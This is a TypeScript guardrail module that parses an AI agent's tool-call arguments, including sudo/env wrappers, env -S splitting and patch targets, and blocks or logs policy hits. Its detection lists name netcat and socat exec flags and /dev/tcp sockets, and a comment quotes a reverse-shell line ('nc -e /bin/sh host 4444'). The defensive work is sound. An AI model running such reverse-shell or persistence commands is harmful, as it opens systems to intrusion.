import { BaseGuardrail, type GuardrailContext, type GuardrailToolCall } from "../base";
import { currentInboundScope, inboundGuardName, nativeInboundMode } from "./mode";
import {
  collectPatchTargets,
  collectToolTargets,
  basenameOf,
  commandVerbs,
  evaluateCommandDeep,
  evaluateCommandText,
  evaluatePathTarget,
  hasSensitiveTarget,
  judgeTokens,
  persistenceTargets,
} from "./policy";
import type { RuleId } from "./types";

/** Argument fields that carry a command this client will run, whatever the tool is named. */
/** A string field holding one command line. */
const commandTextKeys = new Set(["command", "cmd", "script", "scripttext"]);
/** An array whose elements are each a command line of their own. */
const commandListKeys = new Set(["commands"]);
/** A real argv: a program followed by its arguments, already split by the client. */
const argvKeys = new Set(["argv"]);

/** Programs whose next argument is still the command, so a verb after them is in command position. */
const shellWrappers = new Set([
  "sudo",
  "su",
  "env",
  "nohup",
  "timeout",
  "command",
  "xargs",
  "busybox",
  "exec",
  "bash",
  "sh",
  "stdbuf",
  "nice",
  "ionice",
]);

/**
 * Verbs the policy actually has rules for. Joining an argv only describes a command line when one
 * of these sits in command position; otherwise `rg nc .ssh/` would be read as a reverse shell.
 */
const governedVerb = new RegExp(`(?:^|[\\\\/])(?:${commandVerbs.join("|")})(?:\\s|$)`);

/**
 * Value options are per-wrapper: `-P` takes a value for xargs but not for sudo, `-n` for nice but
 * not for sudo. Parsing walks forward from argv[0], so each wrapper's own table is known exactly;
 * a backward scan would have to guess which wrapper an option belongs to.
 */
const valueOptionsByWrapper: Record<string, ReadonlySet<string>> = {
  // `-C` is close-from and `--chdir`/`-D` also take a value for sudo, not only for env.
  sudo: new Set([
    "-u",
    "--user",
    "-g",
    "--group",
    "-p",
    "--prompt",
    "-r",
    "--role",
    "-t",
    "--type",
    "-U",
    "--other-user",
    "-R",
    "--chroot",
    "-T",
    "--command-timeout",
    "-C",
    "--chdir",
    "-D",
  ]),
  env: new Set(["-u", "--unset", "-C", "--chdir", "-S", "--split-string", "-a", "--argv0"]),
  xargs: new Set(["-I", "-n", "-P", "-s", "-d", "-a", "-E", "-L"]),
  timeout: new Set(["-k", "--kill-after", "-s", "--signal"]),
  nice: new Set(["-n", "--adjust"]),
  ionice: new Set(["-c"]),
  stdbuf: new Set(["-i", "-o", "-e"]),
};

const numericOperand = /^(?:[0-9]+(?:\.[0-9]*)?|\.[0-9]+)(?:[eE][+-]?[0-9]+)?[smhd]?$/;

function takesValueOption(word: string, valueOptions: ReadonlySet<string>): boolean {
  if (valueOptions.has(word)) return true;
  if (!/^-[a-zA-Z]+$/.test(word)) return false;
  // The first value-taking member decides: it consumes the next word only when it ends the cluster.
  // `-Pu` consumes root (P takes no value for sudo, u does), while `-uFOOu` already carries its value.
  const letters = word.slice(1);
  for (let index = 0; index < letters.length; index += 1) {
    if (valueOptions.has(`-${letters[index]}`)) return index === letters.length - 1;
  }
  return false;
}

function isEnvSplitOperand(word: string, table: ReadonlySet<string>): boolean {
  if (["-S", "--split-string"].includes(word) || /^--split-string=/.test(word)) return true;
  if (!/^-[a-zA-Z]*S/.test(word)) return false;
  return ![...word.slice(1, word.indexOf("S"))].some((ch) => takesValueOption(`-${ch}`, table));
}

function isWrapperValue(word: string, acceptsNumber: boolean): boolean {
  return /^[A-Za-z_][A-Za-z0-9_]*=/.test(word) || (acceptsNumber && numericOperand.test(word));
}

/** Consume one wrapper's operands and return the index of the command it introduces. */
function consumeOperands(elements: readonly string[], start: number, wrapper: string): number {
  const table = valueOptionsByWrapper[wrapper] ?? new Set<string>();
  const takesNumber = ["timeout", "nice", "ionice", "stdbuf"].includes(wrapper);
  let cursor = start;
  while (cursor < elements.length) {
    const word = elements[cursor];
    // `env --help` prints help and exits: nothing after it is a command.
    if (/^(?:--help|-h|--version|-V)$/.test(word)) return elements.length;
    if (isWrapperValue(word, takesNumber)) {
      cursor += 1;
      continue;
    }
    // A split-string operand carries its own command line, not another command slot.
    if (wrapper === "env" && isEnvSplitOperand(word, table)) return elements.length;
    if (word.startsWith("-")) {
      cursor += takesValueOption(word, table) ? 2 : 1;
      continue;
    }
    break;
  }
  return cursor;
}

// The chain of wrappers and their operands is one walk per argv, not one walk per element: asking
// for every position separately made an array of thousands of wrappers cost the square of its length.
const slotCache = new WeakMap<readonly string[], Set<number>>();

function commandSlots(elements: readonly string[]): Set<number> {
  const cached = slotCache.get(elements);
  if (cached) return cached;
  const slots = new Set<number>([0]);
  let cursor = 0;
  while (cursor < elements.length) {
    const wrapper = basenameOf(elements[cursor]);
    if (!shellWrappers.has(wrapper)) break;
    cursor = consumeOperands(elements, cursor + 1, wrapper);
    slots.add(cursor);
  }
  slotCache.set(elements, slots);
  return slots;
}

function isCommandSlot(elements: readonly string[], index: number): boolean {
  return commandSlots(elements).has(index);
}
function hasCommandSlotInstance(elements: readonly string[]): boolean {
  return elements.some(
    (element, index) => governedVerb.test(element.trim()) && isCommandSlot(elements, index)
  );
}

function isPlainObject(value: unknown): value is Record<string, unknown> {
  return Boolean(value) && typeof value === "object" && !Array.isArray(value);
}

function addAll(into: Set<RuleId>, rules: readonly RuleId[]): void {
  for (const rule of rules) into.add(rule);
}

function isSplitStringFlag(element: string, options: ReadonlySet<string>): boolean {
  if (["-S", "--split-string"].includes(element)) return true;
  if (!/^-[a-zA-Z]*S/.test(element)) return false;
  return ![...element.slice(1, -1)].some((ch) => takesValueOption(`-${ch}`, options));
}

function attachedSplitString(element: string, options: ReadonlySet<string>): string | null {
  const long = element.match(/^--split-string=(.*)$/);
  if (long) return long[1];
  const short = element.match(/^-([a-zA-Z]*?)S(.+)$/);
  if (!short || [...short[1]].some((ch) => takesValueOption(`-${ch}`, options))) return null;
  return short[2];
}

// Only words from a `-S` expansion are counted. An argv is already capped at 64 KB and 20,000 elements,
// so a ceiling above that is unreachable; this one fires on expansion bombs and not on prose.
const MAX_EXPANDED_STEPS = 16_384;
const MAX_ENV_DEPTH = 4;

type WordFrame = { words: readonly string[]; at: number; expanded: boolean };
type EnvScan = {
  stack: WordFrame[];
  options: ReadonlySet<string>;
  command: string[];
  sawSplit: boolean;
  optionsEnded: boolean;
  expandedSteps: number;
  exceeded: boolean;
};

function nextEnvWord(scan: EnvScan): string | undefined {
  for (;;) {
    const top = scan.stack[scan.stack.length - 1];
    if (!top) return undefined;
    if (top.at >= top.words.length) {
      scan.stack.pop();
      continue;
    }
    if (top.expanded && scan.expandedSteps++ > MAX_EXPANDED_STEPS) {
      scan.exceeded = true;
      return undefined;
    }
    return top.words[top.at++];
  }
}

function drainEnvCommand(scan: EnvScan): void {
  for (let word = nextEnvWord(scan); word !== undefined; word = nextEnvWord(scan)) {
    scan.command.push(word);
  }
}

/**
 * `env -S` splices its operand into argv, and env keeps reading option words out of what it just
 * split -- including another `-S` or a nested `env` -- until a command word starts. Tokens are read
 * across frame boundaries so an option's operand is never lost at a frame edge, and each `-S` is
 * visited once instead of re-joining the tail per flag.
 */
function runEnvScan(scan: EnvScan): boolean {
  for (;;) {
    const top = scan.stack[scan.stack.length - 1];
    if (!top) return true;
    const word = nextEnvWord(scan);
    if (word === undefined) return true;
    const step = envOptionStep(scan, word);
    if (step === "stop") return false;
    if (step === "command") {
      // Without a `-S` this pass judges nothing: the ordinary command paths already judge those
      // words, and judging them again here would read a tool's own flags as env's.
      if (!scan.sawSplit) return false;
      scan.command.push(word);
      drainEnvCommand(scan);
      return true;
    }
  }
}

function inspectEnvOptions(
  elements: readonly string[],
  index: number,
  into: Set<RuleId>,
  depth = 0
): void {
  const scan: EnvScan = {
    stack: [{ words: elements, at: index + 1, expanded: false }],
    options: valueOptionsByWrapper.env ?? new Set<string>(),
    command: [],
    sawSplit: false,
    optionsEnded: false,
    expandedSteps: 0,
    exceeded: false,
  };
  const completed = runEnvScan(scan);
  if (scan.exceeded) {
    into.add("UNANALYSABLE_COMMAND");
    return;
  }
  if (!completed) return;
  if (!scan.sawSplit || scan.command.length === 0) return;
  judgeTokens(scan.command, into);
  addAll(into, evaluateCommandText(scan.command.join(" ")));
  if (depth < MAX_ENV_DEPTH && basenameOf(scan.command[0]) === "env") {
    inspectEnvOptions(scan.command, 0, into, depth + 1);
  }
}

/** `-S` handling shared by the attached and the split flag; null when this word is not a `-S`. */
function splitStep(scan: EnvScan, word: string): "stop" | "continue" | null {
  const attached = attachedSplitString(word, scan.options);
  const split = attached === null && isSplitStringFlag(word, scan.options);
  if (attached === null && !split) return null;
  const operand = attached ?? nextEnvWord(scan);
  const words = operand === undefined ? null : splitShellWords(operand);
  if (words === null) return "stop";
  scan.sawSplit = true;
  scan.stack.push({ words, at: 0, expanded: true });
  return "continue";
}

/** How one word before the command behaves under env's option rules. */
function envOptionStep(scan: EnvScan, word: string): "stop" | "continue" | "command" {
  if (isWrapperValue(word, false)) return "continue";
  if (scan.optionsEnded) return "command";
  if (word === "--") {
    scan.optionsEnded = true;
    return "continue";
  }
  if (["--help", "-h", "--version", "-V"].includes(word)) return "stop";
  const split = splitStep(scan, word);
  if (split !== null) return split;
  if (takesValueOption(word, scan.options)) {
    return nextEnvWord(scan) === undefined ? "stop" : "continue";
  }
  return word.startsWith("-") ? "continue" : "command";
}

/** Words inside a `-S` operand under GNU env's quoting and escape rules; null if env rejects it. */
/**
 * One tokenizer over a `-S` operand. All readers advance this single cursor so quoted fragments and
 * escapes append into one word (`'c'rontab` -> `crontab`).
 */
type Tokenizer = {
  text: string;
  at: number;
  cur: string[];
  started: boolean;
  words: string[];
};

/**
 * Escapes GNU `env -S` accepts (measured against coreutils 9.11). Anything else makes `env` exit with
 * "invalid sequence" without running a command. `\_` and `\c` are handled by context.
 */
const ENV_ESCAPES: Record<string, string> = {
  '"': '"',
  "#": "#",
  $: "$",
  "'": "'",
  "\\": "\\",
  f: "\f",
  n: "\n",
  r: "\r",
  t: "\t",
  v: "\v",
};

function pushToken(t: Tokenizer): void {
  t.words.push(t.cur.join(""));
  t.cur = [];
  t.started = false;
}

function outsideEscape(t: Tokenizer): "char" | "separator" | "truncate" | "invalid" {
  const next = t.text[t.at + 1];
  t.at += 2;
  if (next === "_") return "separator";
  if (next === "c") return "truncate";
  const mapped = ENV_ESCAPES[next];
  if (mapped === undefined) return "invalid";
  t.cur.push(mapped);
  return "char";
}

function readSingleQuote(t: Tokenizer): boolean {
  const end = t.text.indexOf("'", t.at + 1);
  if (end === -1) return false;
  t.cur.push(t.text.slice(t.at + 1, end));
  t.at = end + 1;
  return true;
}

function readDoubleQuote(t: Tokenizer): boolean {
  t.at++;
  while (t.at < t.text.length) {
    const ch = t.text[t.at];
    if (ch === '"') {
      t.at++;
      return true;
    }
    if (ch !== "\\") {
      t.cur.push(ch);
      t.at++;
      continue;
    }
    const next = t.text[t.at + 1];
    const mapped = next === "_" ? " " : next === "c" ? undefined : ENV_ESCAPES[next];
    if (mapped === undefined) return false;
    t.cur.push(mapped);
    t.at += 2;
  }
  return false;
}

type StepResult = "continue" | "end" | "fail";

function whitespaceStep(t: Tokenizer): StepResult {
  while (t.at < t.text.length && /\s/.test(t.text[t.at])) t.at++;
  if (t.started) pushToken(t);
  return "continue";
}

function backslashStep(t: Tokenizer): StepResult {
  const kind = outsideEscape(t);
  if (kind === "invalid") return "fail";
  if (kind === "truncate") return "end";
  if (kind === "separator" && t.started) pushToken(t);
  if (kind === "char") t.started = true;
  return "continue";
}

function literalStep(t: Tokenizer, ch: string): StepResult {
  t.started = true;
  if (ch === "'") return readSingleQuote(t) ? "continue" : "fail";
  if (ch === '"') return readDoubleQuote(t) ? "continue" : "fail";
  t.cur.push(ch);
  t.at++;
  return "continue";
}

function shellWordStep(t: Tokenizer): StepResult {
  const ch = t.text[t.at];
  if (ch === undefined) return "end";
  if (/\s/.test(ch)) return whitespaceStep(t);
  if (ch === "#" && !t.started) return "end";
  if (ch === "\\") return backslashStep(t);
  return literalStep(t, ch);
}

/**
 * Words inside a `-S` operand under GNU `env`'s own rules (measured against coreutils 9.11): `\_` is
 * a word separator outside quotes and a space inside `"..."`, `\c` truncates outside quotes and is
 * rejected inside them, `#` starts a comment at a word start, and unknown escapes or unclosed quotes
 * make `env` run nothing (returned as null).
 */
function splitShellWords(text: string): string[] | null {
  const t: Tokenizer = { text, at: 0, cur: [], started: false, words: [] };
  for (;;) {
    const step = shellWordStep(t);
    if (step === "fail") return null;
    if (step === "end") {
      if (t.started) pushToken(t);
      return t.words;
    }
  }
}

/** The bound on an argv array's summed length; an argv has no other size check. */
const MAX_ARGV_TOTAL_CHARS = 64 * 1024;

/** One argv element's sensitive path tokens; its size bound is the array's, applied above. */
function judgeArgvElement(element: string, into: Set<RuleId>): void {
  if (hasSensitiveTarget(element)) into.add("SHELL_SENSITIVE_TARGET");
}

const SOCKET_TOOLS = new Set(["nc", "ncat", "netcat", "socat"]);
// `-l` listens; it does not hand the socket to a program, so it is not in this list.
const EXEC_FLAGS = new Set(["-e", "-c", "--exec", "--sh-exec", "exec:"]);
const INTERPRETERS = new Set([
  "sh",
  "bash",
  "dash",
  "zsh",
  "python",
  "python3",
  "perl",
  "ruby",
  "node",
]);

/**
 * A program invocation that hands its socket to a shell: an argv array carries the same intent as the
 * line the text judge sees (`nc -e /bin/sh host 4444`), but the flags arrive as separate elements and
 * the pattern above never sees them joined.
 */
function judgeArgvSocket(elements: readonly string[], into: Set<RuleId>): void {
  const slot = elements.findIndex((element) => !/^[A-Za-z_][A-Za-z0-9_]*=/.test(element));
  if (slot < 0) return;
  const program = elements[slot].split("/").pop() ?? "";
  const rest = elements.slice(slot + 1);
  if (SOCKET_TOOLS.has(program) && rest.some((element) => EXEC_FLAGS.has(element))) {
    into.add("SHELL_REVERSE_OR_RAW_SOCKET");
    return;
  }
  if (program === "socat" && rest.some((element) => /exec[:=]|EXEC:/i.test(element))) {
    into.add("SHELL_REVERSE_OR_RAW_SOCKET");
    return;
  }
  // An interpreter fed `-c` with a socket in the same element is the same construction one level in.
  if (INTERPRETERS.has(program) && rest.includes("-c")) {
    const code = rest.filter((element) => element !== "-c").join(" ");
    if (/\/dev\/(?:tcp|udp)\/|socket\.|SOCK_STREAM|connect\(/i.test(code)) {
      into.add("SHELL_REVERSE_OR_RAW_SOCKET");
    }
  }
}

function inspectArgvTargets(elements: readonly string[], into: Set<RuleId>): void {
  // An element may embed a path inside a larger string (`python3 -c "print(open('client.key').strip())"`).
  // judgeTokens matches whole path segments and cannot see those. Split each element on the same
  // separators the command judge uses, so a real path token is caught while a quote that merely
  // sits next to code (`'ok'.key // '.note'`) is not read as one.
  // Per element and in total: an array of at-bound elements would otherwise walk megabytes through a
  // pass whose cost is linear in the bytes it is handed.
  if (elements.reduce((sum, element) => sum + element.length, 0) > MAX_ARGV_TOTAL_CHARS) {
    into.add("UNANALYSABLE_COMMAND");
    return;
  }
  for (const element of elements) judgeArgvElement(element, into);
  // cp/mv are judged on their own arguments, never by joining the whole argv: `cp crontab -` copies
  // a file called crontab, and a joined line would read that argument as the crontab command.
  // They are found in command position, so `env cp x ~/.bashrc` is covered as well as a bare cp.
  for (let index = 0; index < elements.length; index += 1) {
    if (!["cp", "mv"].includes(basenameOf(elements[index]))) continue;
    if (!isCommandSlot(elements, index)) continue;
    for (const argument of elements.slice(index + 1)) {
      if (persistenceTargets.test(argument)) into.add("SHELL_PERSISTENCE_TAMPER");
    }
  }
  if (elements.length > 0 && hasCommandSlotInstance(elements)) {
    addAll(into, evaluateCommandText(elements.join(" ")));
  }
}

async function inspectShellBodies(elements: readonly string[], into: Set<RuleId>): Promise<void> {
  for (let index = 0; index + 2 < elements.length; index += 1) {
    if (!isCommandSlot(elements, index)) continue;
    // `/bin/bash -c` and `bash -lc` carry the same body as a bare `bash -c`.
    if (
      /(?:^|[\\/])(?:(?:ba|z|da)?sh|su)$/.test(elements[index]) &&
      /^-[a-z]*c[a-z]*$/.test(elements[index + 1])
    ) {
      addAll(into, await evaluateCommandDeep(elements[index + 2]));
    }
  }
}

async function inspectArgv(
  elements: readonly string[],
  into: Set<RuleId>,
  root: string | null
): Promise<void> {
  judgeTokens(elements, into, root);
  judgeArgvSocket(elements, into);
  for (let index = 0; index < elements.length; index++) {
    if (basenameOf(elements[index]) === "env" && isCommandSlot(elements, index)) {
      inspectEnvOptions(elements, index, into);
    }
  }
  inspectArgvTargets(elements, into);
  await inspectShellBodies(elements, into);
}

async function inspectCommandField(
  value: unknown,
  into: Set<RuleId>,
  root: string | null
): Promise<void> {
  if (typeof value === "string") addAll(into, await evaluateCommandDeep(value, root));
  else if (Array.isArray(value)) {
    await inspectArgv(
      value.filter((entry): entry is string => typeof entry === "string"),
      into,
      root
    );
  }
}

async function inspectCommandList(
  value: unknown,
  into: Set<RuleId>,
  root: string | null
): Promise<void> {
  for (const entry of Array.isArray(value) ? value : [value]) {
    if (typeof entry === "string") addAll(into, await evaluateCommandDeep(entry, root));
  }
}

async function inspectCommands(
  input: unknown,
  into: Set<RuleId>,
  root: string | null
): Promise<void> {
  if (Array.isArray(input)) {
    for (const element of input) await inspectCommands(element, into, root);
    return;
  }
  if (!isPlainObject(input)) return;
  for (const [key, value] of Object.entries(input)) {
    const field = key.toLowerCase();
    if (commandTextKeys.has(field) || argvKeys.has(field))
      await inspectCommandField(value, into, root);
    else if (commandListKeys.has(field)) await inspectCommandList(value, into, root);
    else await inspectCommands(value, into, root);
  }
}

function inspectPatchText(value: string, into: Set<RuleId>, root: string | null): void {
  const patch = collectPatchTargets(value);
  if (patch.malformed || patch.unsupported) {
    into.add(patch.malformed ? "MALFORMED_TOOL_PAYLOAD" : "UNSUPPORTED_TOOL_CARRIER");
    return;
  }
  for (const target of patch.targets) addAll(into, evaluatePathTarget(target, root));
}

function inspectPatchOperation(
  value: Record<string, unknown>,
  into: Set<RuleId>,
  root: string | null
): void {
  if (typeof value.path === "string") addAll(into, evaluatePathTarget(value.path, root));
  if (typeof value.diff === "string") inspectPatchText(value.diff, into, root);
}

function inspectPatches(input: unknown, into: Set<RuleId>, root: string | null): void {
  if (Array.isArray(input)) {
    for (const element of input) inspectPatches(element, into, root);
    return;
  }
  if (!isPlainObject(input)) return;
  for (const [key, value] of Object.entries(input)) {
    if (typeof value === "string" && /^(patch|diff)$/i.test(key)) {
      inspectPatchText(value, into, root);
    } else if (key === "operation" && isPlainObject(value)) {
      inspectPatchOperation(value, into, root);
    } else {
      inspectPatches(value, into, root);
    }
  }
}

/**
 * One tool call's rule hits against a workspace root. Malformed JSON arguments are a policy
 * violation in their own right: an argument string that does not parse to a plain object cannot be
 * inspected, so it is never treated as "nothing found".
 */
export async function evaluateToolCall(
  call: GuardrailToolCall,
  root: string | null
): Promise<readonly RuleId[]> {
  const rules = new Set<RuleId>();
  let input = call.input;

  if (call.encoding === "json" && typeof input === "string") {
    try {
      const parsed: unknown = JSON.parse(input);
      if (!isPlainObject(parsed)) return ["MALFORMED_TOOL_PAYLOAD"];
      input = parsed;
    } catch {
      return ["MALFORMED_TOOL_PAYLOAD"];
    }
  }

  const collected = collectToolTargets(input);
  if (collected.exceeded) return ["INSPECTION_LIMIT"];
  for (const target of collected.targets) addAll(rules, evaluatePathTarget(target, root));

  // A shell tool whose whole input is the command text carries no wrapping object.
  if (typeof input === "string") addAll(rules, await evaluateCommandDeep(input, root));
  await inspectCommands(input, rules, root);
  inspectPatches(input, rules, root);
  return [...rules];
}

// Long enough to identify a call, short enough that a client cannot write a log line with it.
const MAX_LABEL_CHARS = 64;

/**
 * How a refusal names the call it refused: the tool, and its id when the client gave one. Both are
 * client bytes, so control characters are replaced and the result is capped: a 200 KB call id must
 * not become a 200 KB log line or forge one with a newline.
 */
function callLabel(call: GuardrailToolCall): string {
  const bare = call.callId === undefined ? call.name : `${call.name}:${call.callId}`;
  // C1 controls and the line and paragraph separators also split a log line into fragments.
  const printable = bare.replace(/[\u0000-\u001f\u007f-\u009f\u2028\u2029]/g, "?");
  return printable.length > MAX_LABEL_CHARS
    ? `${printable.slice(0, MAX_LABEL_CHARS)}...`
    : printable;
}

/**
 * The policy guardrail. It reads its inspection basis from the sealed request scope, so a flag flip
 * or a rewritten body cannot change what an in-flight request is checked against. Monitor records
 * findings without blocking; off is not registered into the pipeline at all.
 */
export class InboundToolGuard extends BaseGuardrail {
  constructor() {
    // Ahead of the credential and PII maskers: tool arguments are judged on the bytes the client
    // sent, before any masking rewrites them.
    super(inboundGuardName, { priority: 8 });
  }

  getFailureMode(context: GuardrailContext): "open" | "closed" {
    const mode =
      currentInboundScope()?.snapshot.mode ??
      context.inboundGuardMode ??
      nativeInboundMode(context.disabledGuardrails ?? []);
    return mode === "block" || mode === "neutralize" ? "closed" : "open";
  }

  async onToolCall(calls: readonly GuardrailToolCall[], context: GuardrailContext) {
    const scope = currentInboundScope();
    // The registry already resolved the basis; only fall back to config when nobody supplied one.
    const mode =
      scope?.snapshot.mode ??
      context.inboundGuardMode ??
      nativeInboundMode(context.disabledGuardrails ?? []);
    if (mode === "off") return { block: false };

    const root = scope?.snapshot.workspaceRoot ?? null;
    const rules = new Set<RuleId>();
    const answers = new Map<RuleId, string>();
    for (const call of calls) {
      const found = await evaluateToolCall(call, root);
      addAll(rules, found);
      // The first call that earned a rule names itself, so a refusal says which call it refused and
      // on which rule instead of one constant sentence.
      for (const rule of found) if (!answers.has(rule)) answers.set(rule, callLabel(call));
    }
    if (rules.size === 0) return { block: false };

    const meta = { rules: [...rules] };
    const detail = [...rules].map((rule) => `${rule} (${answers.get(rule) ?? "call"})`).join(", ");
    if (mode === "monitor") {
      // A monitor deployment is looking for these; at debug they never reached an operator.
      context.log?.info?.("GUARDRAIL", `inbound tool call findings: ${detail}`);
      return { block: false, meta };
    }
    return { block: true, message: `Tool call rejected by policy: ${detail}`, meta };
  }
}
